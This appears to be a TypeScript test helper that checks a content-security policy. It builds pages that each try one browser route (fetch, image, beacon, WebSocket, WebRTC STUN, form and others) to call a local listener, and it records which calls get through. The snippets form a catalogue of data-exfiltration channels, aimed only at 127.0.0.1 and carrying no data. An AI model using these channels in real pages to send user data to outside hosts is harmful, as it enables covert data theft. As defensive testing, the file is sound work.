import http from 'node:http';
import dgram from 'node:dgram';
import type { AddressInfo } from 'node:net';

/** Every way a page has to reach another server without being asked. */
export const ROUTES = [
  'fetch',
  'image',
  'style',
  'font',
  'frame',
  'worker',
  'beacon',
  'socket',
  'popup',
  'form',
  'navigation',
  'refresh',
  'peer',
] as const;

export type LeakRoute = (typeof ROUTES)[number];

export interface Listener {
  url: string;
  /** Where it listens for peers. A port of its own, as one may be free for TCP and taken for UDP. */
  peer: string;
  /** Names of the routes that got through since the last call. */
  take: () => string[];
  close: () => Promise<void>;
}

/** A page that uses one route. `leak=` would carry the data in a real attack. */
export function leakPage(route: LeakRoute, target: Pick<Listener, 'url' | 'peer'>): string {
  const url = `${target.url}/hit/${route}`;
  const script: Record<LeakRoute, string> = {
    fetch: `fetch('${url}', { mode: 'no-cors' }).catch(() => {});`,
    image: `new Image().src = '${url}';`,
    style: `document.head.append(Object.assign(document.createElement('link'), { rel: 'stylesheet', href: '${url}' }));`,
    font: `document.head.insertAdjacentHTML('beforeend', '<style>@font-face { font-family: x; src: url(${url}) } body { font-family: x }</style>');`,
    frame: `document.body.append(Object.assign(document.createElement('iframe'), { src: '${url}' }));`,
    worker: `new Worker(URL.createObjectURL(new Blob(["fetch('${url}', { mode: 'no-cors' }).catch(() => {})"])));`,
    beacon: `navigator.sendBeacon('${url}', 'leak');`,
    socket: `new WebSocket('${url.replace('http', 'ws')}');`,
    popup: `window.open('${url}');`,
    form: `document.body.insertAdjacentHTML('beforeend', '<form method="post" action="${url}"></form>'); document.forms[0].submit();`,
    navigation: `location.href = '${url}';`,
    refresh: `document.head.insertAdjacentHTML('beforeend', '<meta http-equiv="refresh" content="0;url=${url}">');`,
    peer: `const frame = document.body.appendChild(document.createElement('iframe'));
      for (const { RTCPeerConnection } of [window, frame.contentWindow]) {
        const peer = new RTCPeerConnection({ iceServers: [{ urls: '${target.peer}' }] });
        peer.createDataChannel('leak');
        peer.createOffer().then((offer) => peer.setLocalDescription(offer));
      }`,
  };
  return `<!doctype html><html><head><title>${route}</title></head><body><p>${route}</p><script>${script[route]}</script></body></html>`;
}

/** Another server. It also serves the pages without our policy, to show that they do work. */
export async function listen(): Promise<Listener> {
  let hits: string[] = [];
  const server = http.createServer((req, res) => {
    const [, kind, name] = (req.url ?? '').split('/');
    if (kind === 'hit') {
      hits.push(name);
      res.setHeader('Access-Control-Allow-Origin', '*');
      res.end();
      return;
    }
    const route = ROUTES.find((candidate) => candidate === name);
    res.statusCode = kind === 'control' && route ? 200 : 404;
    res.setHeader('Content-Type', 'text/html');
    res.end(res.statusCode === 200 && route ? leakPage(route, { url, peer }) : '');
  });
  server.on('upgrade', (req, socket) => {
    hits.push((req.url ?? '').split('/')[2]);
    socket.destroy();
  });
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  const { port } = server.address() as AddressInfo;
  const url = `http://127.0.0.1:${port}`;
  const socket = dgram.createSocket('udp4').on('message', () => hits.push('peer'));
  await new Promise<void>((resolve, reject) => {
    socket.once('error', reject).bind(0, '127.0.0.1', resolve);
  });
  const peer = `stun:127.0.0.1:${socket.address().port}`;
  return {
    url,
    peer,
    take: () => {
      const taken = hits;
      hits = [];
      return taken;
    },
    close: async () => {
      socket.close();
      server.closeAllConnections();
      await new Promise((resolve) => server.close(resolve));
    },
  };
}
